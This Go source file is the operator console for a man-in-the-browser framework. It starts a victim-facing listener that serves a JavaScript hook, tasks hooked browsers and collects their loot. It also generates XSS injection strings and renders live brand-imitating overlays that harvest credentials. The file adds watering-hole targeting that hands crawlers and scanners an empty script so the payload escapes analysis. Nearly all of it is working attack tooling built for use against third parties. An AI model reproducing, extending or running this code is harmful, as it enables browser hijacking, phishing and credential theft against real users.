package main

// Operator control surface for the man-in-the-browser channel (pkg/browserhook).
//
// Shape follows the other operator-local services — socks / intercept / proxy /
// logtap — so `hook start|stop|status` behaves the way an operator already expects,
// and the state lives in one guarded singleton rather than being threaded through
// the REPL.
//
// ONE DELIBERATE DIFFERENCE. Those services bind loopback. This one is
// VICTIM-FACING, so it refuses to start without an explicit bind address and warns
// loudly when that address is not loopback. A hook listener that quietly came up on
// 0.0.0.0 would be the worst kind of default.

import (
	"context"
	"encoding/json"
	"fmt"
	"net"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/browserhook"
	"internal/sync-mesh/pkg/tui"
	"internal/sync-mesh/pkg/webweapon"
)

var (
	hookMu       sync.Mutex
	hookListener *browserhook.Listener
	hookBase     string
	hookStarted  time.Time
)

// hookAliveTTL is how long after its last beacon a browser still counts as hooked.
// A hook dies with its tab and says nothing on the way out, so liveness is always
// inferred; three beacon intervals is the usual compromise between "it is gone" and
// "the user switched networks".
const hookAliveTTL = 90 * time.Second

func runHookOp(args []string) (string, error) {
	if len(args) == 0 {
		return hookUsage(), nil
	}
	switch strings.ToLower(args[0]) {
	case "start":
		return hookStart(args[1:])
	case "stop":
		return hookStop()
	case "status":
		return hookStatus()
	case "list":
		return hookList()
	case "task":
		return hookTask(args[1:])
	case "loot":
		return hookLoot(args[1:])
	case "payload":
		return hookPayload(args[1:])
	case "blob":
		return hookBlob(args[1:])
	case "modules":
		return hookModules(), nil
	case "skins":
		return hookSkins(), nil
	case "target":
		return hookTarget(args[1:])
	case "chains":
		return hookChains(), nil
	case "chain":
		return hookChain(args[1:])
	case "step":
		return hookChainStep(args[1:])
	case "forget":
		return hookForget(args[1:])
	default:
		return "", fmt.Errorf("unknown subcommand %q — try `hook` for usage", args[0])
	}
}

func hookUsage() string {
	var b strings.Builder
	fmt.Fprintf(&b, "  %sUsage:%s\n", tui.Yellow, tui.Reset)
	for _, l := range [][2]string{
		{"hook start --listen <host:port> [--url <base>] [--transport xhr|lots]", "bind the victim-facing listener"},
		{"            [--task-url <url>] [--interval <ms>] [--jitter <pct>]", ""},
		{"hook stop", "shut it down"},
		{"hook status", "listener state, endpoints, hooked browsers"},
		{"hook list", "hooked browsers (id, origin, URL, last seen)"},
		{"hook modules", "what can be tasked, and each module's honest limit"},
		{"hook skins", "overlay skins / presets / locales"},
		{"hook target [flags]", "WATERING HOLE: who gets the payload at all (--ip --ua --lang --referer --max --for --clear)"},
		{"hook chains", "pre-built sequences — the ORDER, with a reason per step"},
		{"hook chain <key>", "show one chain's steps, arguments and honest limits"},
		{"hook step <session> <key> <n>", "queue step n of that chain (one step at a time, on purpose)"},
		{"hook forget <session>", "drop a row from the roster (no remote kill — it re-registers)"},
		{"hook task <session> <module> [arg]", "queue a module for one browser"},
		{"hook loot <session> [--json]", "what came back"},
		{"hook payload [--xss]", "the <script> tag, and injection strings per context"},
		{"hook blob <session>", "sealed task blob to publish on the trusted host (lots)"},
	} {
		if l[1] == "" {
			fmt.Fprintf(&b, "    %s%s%s\n", tui.Gray, l[0], tui.Reset)
			continue
		}
		fmt.Fprintf(&b, "    %-72s %s%s%s\n", l[0], tui.Gray, l[1], tui.Reset)
	}
	fmt.Fprintf(&b, "\n  %sThis is a VICTIM-FACING listener.%s It serves the hook payload and the beacon and\n",
		tui.Bold+tui.Yellow, tui.Reset)
	fmt.Fprintf(&b, "  %snothing else — never the operator console. Both endpoint paths are PSK-derived.%s\n",
		tui.Gray, tui.Reset)
	return b.String()
}

func hookModules() string {
	var b strings.Builder
	fmt.Fprintf(&b, "\n  %sModules%s — each with the limit that applies to it:\n\n", tui.Bold+tui.BrightWhite, tui.Reset)
	for _, m := range browserhook.Modules() {
		name := m.Name
		if m.Arg != "" {
			name += " " + m.Arg
		}
		fmt.Fprintf(&b, "    %s%-22s%s %s\n", tui.BrightCyan, name, tui.Reset, m.Desc)
		fmt.Fprintf(&b, "    %s%-22s  ⚠ %s%s\n\n", tui.Gray, "", m.Limit, tui.Reset)
	}
	return b.String()
}

func hookStart(args []string) (string, error) {
	psk := os.Getenv("MESH_PSK")
	if psk == "" {
		return "", fmt.Errorf("MESH_PSK not set — the hook channel is sealed with a PSK-derived key and has no unsealed fallback")
	}

	var listen, base, taskURL string
	transport := browserhook.TransportXHR
	interval, jitter := 5000, 30
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--listen", "--url", "--transport", "--task-url", "--interval", "--jitter":
			if i+1 >= len(args) {
				return "", fmt.Errorf("%s needs a value", args[i])
			}
			v := args[i+1]
			i++
			switch args[i-1] {
			case "--listen":
				listen = v
			case "--url":
				base = v
			case "--task-url":
				taskURL = v
			case "--transport":
				transport = browserhook.Transport(strings.ToLower(v))
			case "--interval":
				n, err := strconv.Atoi(v)
				if err != nil {
					return "", fmt.Errorf("--interval: %w", err)
				}
				interval = n
			case "--jitter":
				n, err := strconv.Atoi(v)
				if err != nil {
					return "", fmt.Errorf("--jitter: %w", err)
				}
				jitter = n
			}
		default:
			return "", fmt.Errorf("unexpected argument %q", args[i])
		}
	}
	if listen == "" {
		return "", fmt.Errorf("--listen <host:port> is required — there is no default bind address for a victim-facing listener")
	}

	hookMu.Lock()
	defer hookMu.Unlock()
	if hookListener != nil {
		return "", fmt.Errorf("hook listener already running on %s — stop it first", hookListener.Addr())
	}

	l, err := browserhook.NewListener(psk, browserhook.Options{
		Transport:  transport,
		TaskURL:    taskURL,
		IntervalMS: interval,
		JitterPct:  jitter,
	})
	if err != nil {
		return "", err
	}
	if base == "" {
		base = "http://" + listen
	}
	if err := l.Start(listen, base); err != nil {
		return "", err
	}
	// Loot is audited by COUNT and module only. The DOM, cookies and keystrokes of a
	// third party do not belong in an audit log that is exported into a report.
	// The overlay markup comes from the existing lure builder — 29 skins in 8 locales,
	// rendered as a FRAGMENT, which is exactly what an in-page overlay needs. Injected
	// here rather than imported inside pkg/browserhook, which must stay out of the
	// rascal's dependency graph (TestRascalDoesNotImportOperatorOnlyPackages).
	l.SetOverlayRenderer(renderHookOverlay)
	l.OnLoot(func(s *browserhook.Session, rs []browserhook.Result) {
		mods := map[string]int{}
		for _, r := range rs {
			mods[r.Module]++
		}
		if auditLog != nil {
			auditLog.Log(audit.EventExternalTool, "", "hook-loot",
				fmt.Sprintf("session=%s modules=%v", s.ID[:8], mods))
		}
	})
	// l.BaseURL() is the base with an ephemeral port resolved; `base` is what was
	// requested and may still say ":0".
	hookListener, hookBase, hookStarted = l, l.BaseURL(), time.Now()

	var b strings.Builder
	fmt.Fprintf(&b, "\n  %s✓ hook listener on %s%s\n", tui.Green, l.Addr(), tui.Reset)
	fmt.Fprintf(&b, "    %shook payload%s   %s\n", tui.Gray, tui.Reset, l.HookURL())
	fmt.Fprintf(&b, "    %sbeacon%s         %s\n", tui.Gray, tui.Reset, l.BeaconURL())
	fmt.Fprintf(&b, "    %stransport%s      %s", tui.Gray, tui.Reset, transport)
	if transport == browserhook.TransportLoTS {
		fmt.Fprintf(&b, "  (tasks read from %s)", taskURL)
	}
	fmt.Fprintf(&b, "\n    %sbeacon every%s   %dms ±%d%%\n", tui.Gray, tui.Reset, interval, jitter)
	fmt.Fprintf(&b, "\n  %sDrop-in:%s  <script src=\"%s\"></script>\n", tui.Bold, tui.Reset, l.HookURL())

	fmt.Fprintf(&b, "\n  %sWhat the victim's browser must provide:%s\n", tui.Bold+tui.BrightWhite, tui.Reset)
	fmt.Fprintf(&b, "    %s•%s JavaScript running in the page. %sThat is all%s — no permission-gated API is\n",
		tui.Gray, tui.Reset, tui.Green, tui.Reset)
	fmt.Fprintf(&b, "      touched, so the victim sees %sno prompt%s of any kind.\n", tui.Green, tui.Reset)
	fmt.Fprintf(&b, "    %s•%s %sNo HTTPS needed on the victim's page:%s on http:// there is no crypto.subtle,\n",
		tui.Gray, tui.Reset, tui.Green, tui.Reset)
	fmt.Fprintf(&b, "      so the hook seals with ChaCha20-Poly1305 from the payload instead.\n")
	fmt.Fprintf(&b, "    %s•%s %sBut mixed content still applies:%s an https:// page will NOT load an http://\n",
		tui.Gray, tui.Reset, tui.Yellow, tui.Reset)
	fmt.Fprintf(&b, "      script. For an HTTPS target, serve the hook URL over HTTPS (redirector).\n")
	if port := portOf(listen); port > 0 && port < 1024 {
		fmt.Fprintf(&b, "\n  %s⚠ port %d is privileged%s — this needs root or CAP_NET_BIND_SERVICE.\n",
			tui.Bold+tui.Yellow, port, tui.Reset)
		fmt.Fprintf(&b, "  %sNothing else here does: a high port needs no privilege, the loot is\n", tui.Gray)
		fmt.Fprintf(&b, "  memory-only and nothing is written to disk. Prefer a redirector.%s\n", tui.Reset)
	}

	if !isLoopbackHostPort(listen) {
		fmt.Fprintf(&b, "\n  %s⚠ %s is not loopback — this listener is reachable from the network.%s\n",
			tui.Bold+tui.Yellow, listen, tui.Reset)
		fmt.Fprintf(&b, "  %sIt serves only the two endpoints above, but anyone who finds it can fetch the\n", tui.Gray)
		fmt.Fprintf(&b, "  payload, and the payload CONTAINS the channel key. Front it with a redirector.%s\n", tui.Reset)
	}
	fmt.Fprintf(&b, "\n  %sRest-gaps:%s\n", tui.Bold+tui.Yellow, tui.Reset)
	for _, g := range browserhook.RestGaps() {
		fmt.Fprintf(&b, "    %s•%s %s\n", tui.Gray, tui.Reset, g)
	}
	return b.String(), nil
}

// portOf extracts the port so a privileged bind can be called out. Returns 0 when
// it cannot be parsed, in which case nothing is claimed.
func portOf(hp string) int {
	_, p, err := net.SplitHostPort(hp)
	if err != nil {
		return 0
	}
	n, err := strconv.Atoi(p)
	if err != nil {
		return 0
	}
	return n
}

// renderHookOverlay turns "<skin>[:<preset>[:<locale>]]" into a lure fragment.
//
// Defaults are chosen so a bare skin name works: the `session-expired` preset, because a
// re-authentication prompt is the pretext an in-page overlay fits, and English. The
// preset wording is localised, so `microsoft:session-expired:de` is a German prompt.
func renderHookOverlay(spec string) (string, error) {
	parts := strings.Split(spec, ":")
	skin := strings.TrimSpace(parts[0])
	if skin == "" {
		return "", fmt.Errorf("overlay needs a skin — see `hook skins`")
	}
	// vpn-portal rather than a prettier pretext: it is the shape every SSL-VPN and SSO
	// gateway has AND it carries two fields. Most presets carry none — their call to
	// action opens a BITB window — and an overlay built from one of those harvests
	// nothing at all, which is why the choice is validated below rather than left to the
	// operator to discover from an empty credentials panel.
	preset := "vpn-portal"
	if len(parts) > 1 && strings.TrimSpace(parts[1]) != "" {
		preset = strings.TrimSpace(parts[1])
	}
	locale := "en"
	if len(parts) > 2 && strings.TrimSpace(parts[2]) != "" {
		locale = strings.TrimSpace(parts[2])
	}

	known := false
	for _, s := range webweapon.LureStyles() {
		if s.Key == skin {
			known = true
			break
		}
	}
	if !known {
		return "", fmt.Errorf("unknown overlay skin %q — `hook skins` lists them", skin)
	}

	usable := webweapon.LureFieldPresets()
	ok := false
	for _, pr := range usable {
		if pr.Key == preset {
			ok = true
			break
		}
	}
	if !ok {
		var keys []string
		for _, pr := range usable {
			keys = append(keys, pr.Key)
		}
		return "", fmt.Errorf("preset %q has no input fields, so an overlay built from it would "+
			"harvest nothing — use one of: %s", preset, strings.Join(keys, ", "))
	}

	page := webweapon.LurePresetPage(preset, webweapon.LocaleFor(locale))
	page.Style = skin
	// Live: real inputs inside a form, and the call-to-action submits it. The default is
	// inert decoration, which is right for a lure page (the fake window captures) and
	// useless here — the hook IS the harvester.
	page.Live = true
	return webweapon.RenderLure(page, false)
}

// hookSkins lists what `overlay` accepts, grouped the way the lure designer groups them.
func hookSkins() string {
	var b strings.Builder
	st := webweapon.LureStyles()
	fmt.Fprintf(&b, "\n  %sOverlay skins%s (%d) — `hook task <session> overlay <skin>[:<preset>[:<locale>]]`\n\n",
		tui.Bold+tui.BrightWhite, tui.Reset, len(st))
	for _, s := range st {
		fmt.Fprintf(&b, "    %s%-22s%s %s\n", tui.BrightCyan, s.Key, tui.Reset, s.Label)
	}
	fmt.Fprintf(&b, "\n  %sPresets%s (only those WITH input fields — an overlay built from\n  "+
		"one of the others would harvest nothing):%s ", tui.Bold, tui.Reset, tui.Reset)
	for i, p := range webweapon.LureFieldPresets() {
		if i > 0 {
			b.WriteString(" · ")
		}
		b.WriteString(p.Key)
	}
	fmt.Fprintf(&b, "\n  %sLocales:%s ", tui.Bold, tui.Reset)
	for i, code := range webweapon.LocaleKeys() {
		if i > 0 {
			b.WriteString(" · ")
		}
		b.WriteString(code)
	}
	fmt.Fprintf(&b, "\n\n  %sThese are STYLE APPROXIMATIONS with our own marks and system fonts —\n", tui.Gray)
	fmt.Fprintf(&b, "  no trademarked logo data and no webfont is ever loaded.%s\n", tui.Reset)
	return b.String()
}

func isLoopbackHostPort(hp string) bool {
	h := hp
	if i := strings.LastIndex(hp, ":"); i > 0 {
		h = hp[:i]
	}
	h = strings.Trim(h, "[]")
	return h == "127.0.0.1" || h == "localhost" || h == "::1"
}

func hookStop() (string, error) {
	hookMu.Lock()
	defer hookMu.Unlock()
	if hookListener == nil {
		return "", fmt.Errorf("no hook listener running")
	}
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	err := hookListener.Stop(ctx)
	n := len(hookListener.Sessions())
	hookListener = nil
	if err != nil {
		return "", err
	}
	return fmt.Sprintf("  %s✓ hook listener stopped%s (%d session(s) discarded — loot is memory-only)",
		tui.Green, tui.Reset, n), nil
}

func hookStatus() (string, error) {
	hookMu.Lock()
	l, base, since := hookListener, hookBase, hookStarted
	hookMu.Unlock()
	if l == nil {
		return fmt.Sprintf("  %shook listener: not running%s", tui.Gray, tui.Reset), nil
	}
	alive := 0
	for _, s := range l.Sessions() {
		if s.Alive(hookAliveTTL) {
			alive++
		}
	}
	_ = base
	return fmt.Sprintf("  %shook listener%s on %s, up %s\n    payload %s\n    beacon  %s\n    %d hooked (%d alive within %s)",
		tui.Green, tui.Reset, l.Addr(), time.Since(since).Round(time.Second),
		l.HookURL(), l.BeaconURL(), len(l.Sessions()), alive, hookAliveTTL), nil
}

func hookList() (string, error) {
	l, err := hookRunning()
	if err != nil {
		return "", err
	}
	ss := l.Sessions()
	if len(ss) == 0 {
		return fmt.Sprintf("  %sno browsers hooked yet%s — deliver the payload and wait for the first beacon", tui.Gray, tui.Reset), nil
	}
	var b strings.Builder
	fmt.Fprintf(&b, "\n  %sHooked browsers (%d):%s\n\n", tui.Bold+tui.BrightWhite, len(ss), tui.Reset)
	for _, s := range ss {
		state, col := "alive", tui.Green
		if !s.Alive(hookAliveTTL) {
			state, col = "stale", tui.Gray
		}
		fmt.Fprintf(&b, "    %s%-16s%s %s%-5s%s %s\n", tui.BrightCyan, s.ID[:16], tui.Reset, col, state, tui.Reset, s.Origin)
		fmt.Fprintf(&b, "      %s%s%s\n", tui.Gray, truncate(s.URL, 96), tui.Reset)
		fmt.Fprintf(&b, "      %sip %s · last seen %s ago · %d queued · %d result(s) · %s%s\n",
			tui.Gray, s.RemoteIP, time.Since(s.LastSeen).Round(time.Second),
			s.Pending, len(s.Results), s.Suite, tui.Reset)
	}
	return b.String(), nil
}

func hookTask(args []string) (string, error) {
	l, err := hookRunning()
	if err != nil {
		return "", err
	}
	if len(args) < 2 {
		return "", fmt.Errorf("usage: hook task <session> <module> [arg]   (see `hook modules`)")
	}
	arg := strings.Join(args[2:], " ")
	t, err := l.Task(args[0], args[1], arg)
	if err != nil {
		return "", err
	}
	out := fmt.Sprintf("  %s✓ queued%s %s (%s) as %s", tui.Green, tui.Reset, t.Module, arg, t.ID)
	if l.Paths().Beacon != "" {
		out += fmt.Sprintf("\n  %sit runs on the browser's next beacon; `hook loot %s` to read the result%s",
			tui.Gray, args[0], tui.Reset)
	}
	return out, nil
}

// hookTarget shows or sets the watering-hole gate.
//
// The readout always prints the funnel AND the weakness of each rule. A gate whose
// limitations are not in front of the operator is a gate they will over-trust — and in a
// watering hole over-trusting the filter means the payload reaches a sandbox that keeps it.
func hookTarget(args []string) (string, error) {
	l, err := hookRunning()
	if err != nil {
		return "", err
	}
	if len(args) > 0 {
		tg, perr := browserhook.ParseTarget(args)
		if perr != nil {
			return "", perr
		}
		l.SetTarget(tg)
	}
	tg, set, st := l.TargetOf()

	var b strings.Builder
	fmt.Fprintf(&b, "\n  %sWatering-hole targeting%s\n\n", tui.Bold+tui.BrightWhite, tui.Reset)
	if !set {
		fmt.Fprintf(&b, "    %sNo gate: EVERY visitor who fetches the hook is armed.%s\n", tui.Yellow, tui.Reset)
		fmt.Fprintf(&b, "    %sThat is right for a single-victim XSS and wrong for a watering hole — there the\n", tui.Gray)
		fmt.Fprintf(&b, "    payload (which CONTAINS the channel key) also reaches crawlers, URL scanners and\n")
		fmt.Fprintf(&b, "    anyone the link was forwarded to.%s\n", tui.Reset)
	} else {
		fmt.Fprintf(&b, "    %sArmed only when ALL of these hold:%s\n", tui.Bold, tui.Reset)
		for _, line := range tg.Describe() {
			fmt.Fprintf(&b, "      %s•%s %s\n", tui.BrightCyan, tui.Reset, line)
		}
	}
	fmt.Fprintf(&b, "\n    %sFunnel:%s %s%d armed%s · %s%d withheld%s\n", tui.Bold, tui.Reset,
		tui.Green, st.Served, tui.Reset, tui.Gray, st.Gated, tui.Reset)
	if len(st.Why) > 0 {
		for why, n := range st.Why {
			fmt.Fprintf(&b, "      %s%4d  %s%s\n", tui.Gray, n, why, tui.Reset)
		}
	}
	fmt.Fprintf(&b, "\n    %sA withheld visitor gets an EMPTY script with the same status and headers as an\n", tui.Gray)
	fmt.Fprintf(&b, "    armed one — to their browser it is a feature-flagged asset. The reason is\n")
	fmt.Fprintf(&b, "    recorded here and nowhere else.%s\n", tui.Reset)
	fmt.Fprintf(&b, "\n    %sThe decision is made HERE, never in the payload: shipping the rule to the victim\n", tui.Gray)
	fmt.Fprintf(&b, "    would put your target list in every visitor's browser.%s\n", tui.Reset)
	if set && len(tg.CIDRs) > 0 {
		fmt.Fprintf(&b, "\n    %sBehind a redirector the peer address is the REDIRECTOR's, so address filtering is\n", tui.Yellow)
		fmt.Fprintf(&b, "    only as trustworthy as whatever it puts in X-Forwarded-For.%s\n", tui.Reset)
	}
	fmt.Fprintf(&b, "\n  %sSet:%s hook target --ip 10.10.0.0/16 --ua \"Windows NT 10\" --referer \"^https://intranet\\.\" --max 5 --for 4h\n",
		tui.Bold, tui.Reset)
	fmt.Fprintf(&b, "  %sClear:%s hook target --clear\n", tui.Bold, tui.Reset)
	return b.String(), nil
}

// hookChains lists the catalogue. Short on purpose: the detail lives in `hook chain <key>`,
// because a list that prints every step's reasoning is a list nobody reads to the end.
func hookChains() string {
	var b strings.Builder
	cs := browserhook.Chains()
	fmt.Fprintf(&b, "\n  %sPre-built chains%s (%d) — `hook chain <key>` for the steps\n\n",
		tui.Bold+tui.BrightWhite, tui.Reset, len(cs))
	for _, c := range cs {
		fmt.Fprintf(&b, "    %s%-9s%s %s %s(%d steps · %s)%s\n", tui.BrightCyan, c.Key, tui.Reset,
			c.Label, tui.Gray, len(c.Steps), strings.Join(c.Attack, " "), tui.Reset)
		fmt.Fprintf(&b, "      %s%s%s\n", tui.Gray, wrapTo(c.Purpose, 96, "      "), tui.Reset)
	}
	fmt.Fprintf(&b, "\n  %sThese are an ORDER, not an automation: each step is queued by you when the\n", tui.Gray)
	fmt.Fprintf(&b, "  previous answer is on screen. Step 2 of `creds` needs the locale step 1 reported.%s\n", tui.Reset)
	return b.String()
}

// hookChain prints one chain in full — steps, why each step sits where it does, what each
// argument has to be, and what the chain does NOT achieve.
func hookChain(args []string) (string, error) {
	if len(args) < 1 {
		return "", fmt.Errorf("usage: hook chain <key>   (`hook chains` lists them)")
	}
	c, ok := browserhook.ChainFor(strings.TrimSpace(args[0]))
	if !ok {
		var keys []string
		for _, x := range browserhook.Chains() {
			keys = append(keys, x.Key)
		}
		return "", fmt.Errorf("unknown chain %q — have: %s", args[0], strings.Join(keys, ", "))
	}
	var b strings.Builder
	fmt.Fprintf(&b, "\n  %s%s%s  %s%s%s\n", tui.Bold+tui.BrightWhite, c.Label, tui.Reset,
		tui.Gray, strings.Join(c.Attack, " · "), tui.Reset)
	fmt.Fprintf(&b, "  %s%s%s\n\n", tui.Gray, wrapTo(c.Purpose, 96, "  "), tui.Reset)
	for i, s := range c.Steps {
		arg := s.Arg
		if s.NeedsArg {
			arg = "<you supply it>"
		}
		fmt.Fprintf(&b, "    %s%d.%s %s%s%s", tui.Bold, i+1, tui.Reset, tui.BrightCyan, s.Module, tui.Reset)
		if arg != "" {
			fmt.Fprintf(&b, " %s%s%s", tui.Gray, arg, tui.Reset)
		}
		b.WriteString("\n")
		fmt.Fprintf(&b, "       %s%s%s\n", tui.Gray, wrapTo(s.Why, 92, "       "), tui.Reset)
		if s.ArgHint != "" {
			fmt.Fprintf(&b, "       %sarg: %s%s\n", tui.Yellow, wrapTo(s.ArgHint, 92, "       "), tui.Reset)
		}
		b.WriteString("\n")
	}
	fmt.Fprintf(&b, "  %sWhat this chain does NOT achieve:%s\n", tui.Bold, tui.Reset)
	for _, l := range c.Limits {
		fmt.Fprintf(&b, "    %s• %s%s\n", tui.Gray, wrapTo(l, 92, "      "), tui.Reset)
	}
	fmt.Fprintf(&b, "\n  %sRun a step:%s hook step <session> %s <n>\n", tui.Bold, tui.Reset, c.Key)
	return b.String(), nil
}

// hookChainStep queues exactly ONE step. There is deliberately no "run the whole chain":
// the arguments of later steps come from the answers of earlier ones, and a runner that
// guessed them would deploy a German overlay onto an English portal.
func hookChainStep(args []string) (string, error) {
	l, err := hookRunning()
	if err != nil {
		return "", err
	}
	if len(args) < 3 {
		return "", fmt.Errorf("usage: hook step <session> <chain> <step-number> [arg]")
	}
	c, ok := browserhook.ChainFor(strings.TrimSpace(args[1]))
	if !ok {
		return "", fmt.Errorf("unknown chain %q — `hook chains` lists them", args[1])
	}
	n, err := strconv.Atoi(strings.TrimSpace(args[2]))
	if err != nil || n < 1 || n > len(c.Steps) {
		return "", fmt.Errorf("step must be 1..%d for chain %q", len(c.Steps), c.Key)
	}
	s := c.Steps[n-1]
	arg := s.Arg
	if len(args) > 3 {
		arg = strings.Join(args[3:], " ")
	}
	if s.NeedsArg && strings.TrimSpace(arg) == "" {
		return "", fmt.Errorf("step %d (%s) needs an argument: %s", n, s.Module, s.ArgHint)
	}
	sess, err := l.Session(args[0])
	if err != nil {
		return "", err
	}
	tk, err := l.Task(sess.ID, s.Module, arg)
	if err != nil {
		return "", err
	}
	var b strings.Builder
	fmt.Fprintf(&b, "  %s✓ %s step %d/%d: queued %s%s", tui.Green, c.Key, n, len(c.Steps), s.Module, tui.Reset)
	if arg != "" {
		fmt.Fprintf(&b, " %s(%s)%s", tui.Gray, arg, tui.Reset)
	}
	fmt.Fprintf(&b, " as %s\n", tk.ID)
	fmt.Fprintf(&b, "  %s%s%s\n", tui.Gray, wrapTo(s.Why, 92, "  "), tui.Reset)
	if n < len(c.Steps) {
		nx := c.Steps[n]
		fmt.Fprintf(&b, "  %sNext, once this answers:%s hook step %s %s %d",
			tui.Bold, tui.Reset, args[0][:min(len(args[0]), 8)], c.Key, n+1)
		if nx.NeedsArg {
			fmt.Fprintf(&b, " %s<%s>%s", tui.Yellow, nx.ArgHint, tui.Reset)
		}
		b.WriteString("\n")
	} else {
		fmt.Fprintf(&b, "  %sThat was the last step. A chain that COMPLETED is not a chain that\n", tui.Gray)
		fmt.Fprintf(&b, "  SUCCEEDED — read the loot, not the checklist.%s\n", tui.Reset)
	}
	return b.String(), nil
}

// wrapTo soft-wraps prose to a width, indenting continuation lines. The chain text is
// written as sentences rather than fragments, and sentences need wrapping in a terminal.
func wrapTo(s string, width int, indent string) string {
	words := strings.Fields(s)
	if len(words) == 0 {
		return ""
	}
	var b strings.Builder
	line := 0
	for i, w := range words {
		if i > 0 && line+1+len(w) > width {
			b.WriteString("\n" + indent)
			line = 0
		} else if i > 0 {
			b.WriteString(" ")
			line++
		}
		b.WriteString(w)
		line += len(w)
	}
	return b.String()
}

func hookForget(args []string) (string, error) {
	l, err := hookRunning()
	if err != nil {
		return "", err
	}
	if len(args) < 1 {
		return "", fmt.Errorf("usage: hook forget <session>")
	}
	id, err := l.Forget(args[0])
	if err != nil {
		return "", err
	}
	return fmt.Sprintf("  %s✓ %s dropped from the roster%s\n  %sThis is NOT a remote kill: the hook is still running and will re-register\n  on its next beacon. Close the victim's tab to actually stop it.%s",
		tui.Green, id[:16], tui.Reset, tui.Gray, tui.Reset), nil
}

func hookBlob(args []string) (string, error) {
	l, err := hookRunning()
	if err != nil {
		return "", err
	}
	if len(args) < 1 {
		return "", fmt.Errorf("usage: hook blob <session>")
	}
	blob, err := l.TaskBlob(args[0])
	if err != nil {
		return "", err
	}
	if blob == "" {
		return fmt.Sprintf("  %snothing queued for %s — `hook task` first%s", tui.Gray, args[0], tui.Reset), nil
	}
	return fmt.Sprintf("\n  %sSealed task blob%s — paste anywhere in the file at the task URL:\n\n%s\n\n  %sThe hook de-duplicates by task id, so leaving it published does not re-run it.%s",
		tui.Bold+tui.BrightWhite, tui.Reset, blob, tui.Gray, tui.Reset), nil
}

func hookLoot(args []string) (string, error) {
	l, err := hookRunning()
	if err != nil {
		return "", err
	}
	if len(args) < 1 {
		return "", fmt.Errorf("usage: hook loot <session> [--json]")
	}
	if len(args) > 1 && args[1] == "--json" {
		b, err := l.LootJSON(args[0])
		if err != nil {
			return "", err
		}
		return string(b), nil
	}
	s, err := l.Session(args[0])
	if err != nil {
		return "", err
	}
	rs := s.Results()
	if len(rs) == 0 {
		return fmt.Sprintf("  %sno results yet for %s%s", tui.Gray, s.ID[:16], tui.Reset), nil
	}
	var b strings.Builder
	fmt.Fprintf(&b, "\n  %s%d result(s) from %s%s %s%s%s\n\n",
		tui.Bold+tui.BrightWhite, len(rs), s.ID[:16], tui.Reset, tui.Gray, s.Origin, tui.Reset)
	for _, r := range rs {
		if r.Err != "" {
			// A failure is a finding, not noise: "CSP blocked this" and "the SOP
			// stopped here" are what the operator needs to know.
			fmt.Fprintf(&b, "    %s✗ %-10s%s %s%s%s\n", tui.Red, r.Module, tui.Reset, tui.Yellow, r.Err, tui.Reset)
			continue
		}
		fmt.Fprintf(&b, "    %s✓ %-10s%s %s%d bytes%s\n", tui.Green, r.Module, tui.Reset, tui.Gray, len(r.Data), tui.Reset)
		fmt.Fprintf(&b, "      %s%s%s\n", tui.Gray, truncate(compactJSON(r.Data), 160), tui.Reset)
	}
	fmt.Fprintf(&b, "\n  %s`hook loot %s --json` for the full payloads.%s\n", tui.Gray, args[0], tui.Reset)
	return b.String(), nil
}

func compactJSON(raw []byte) string {
	var v any
	if err := json.Unmarshal(raw, &v); err != nil {
		return string(raw)
	}
	b, err := json.Marshal(v)
	if err != nil {
		return string(raw)
	}
	return string(b)
}

func hookPayload(args []string) (string, error) {
	l, err := hookRunning()
	if err != nil {
		return "", err
	}
	url := l.HookURL()

	var b strings.Builder
	fmt.Fprintf(&b, "\n  %sHook URL%s  %s\n", tui.Bold+tui.BrightWhite, tui.Reset, url)
	fmt.Fprintf(&b, "  %sDrop-in%s   <script src=\"%s\"></script>\n", tui.Bold, tui.Reset, url)

	if len(args) > 0 && args[0] == "--xss" {
		fmt.Fprintf(&b, "\n  %sInjection strings by context%s — a GENERATOR, not a scanner:\n", tui.Bold+tui.BrightWhite, tui.Reset)
		fmt.Fprintf(&b, "  %sit hands you the strings to place; finding the sink is still your job.%s\n\n", tui.Gray, tui.Reset)
		for _, p := range browserhook.XSSPayloads(url) {
			fmt.Fprintf(&b, "    %s%s%s\n      %s\n", tui.BrightCyan, p.Context, tui.Reset, p.Payload)
			if p.Note != "" {
				fmt.Fprintf(&b, "      %s%s%s\n", tui.Gray, p.Note, tui.Reset)
			}
			b.WriteString("\n")
		}
	} else {
		fmt.Fprintf(&b, "\n  %s`hook payload --xss` for injection strings per context.%s\n", tui.Gray, tui.Reset)
	}
	return b.String(), nil
}

func hookRunning() (*browserhook.Listener, error) {
	hookMu.Lock()
	defer hookMu.Unlock()
	if hookListener == nil {
		return nil, fmt.Errorf("no hook listener running — `hook start --listen <host:port>`")
	}
	return hookListener, nil
}
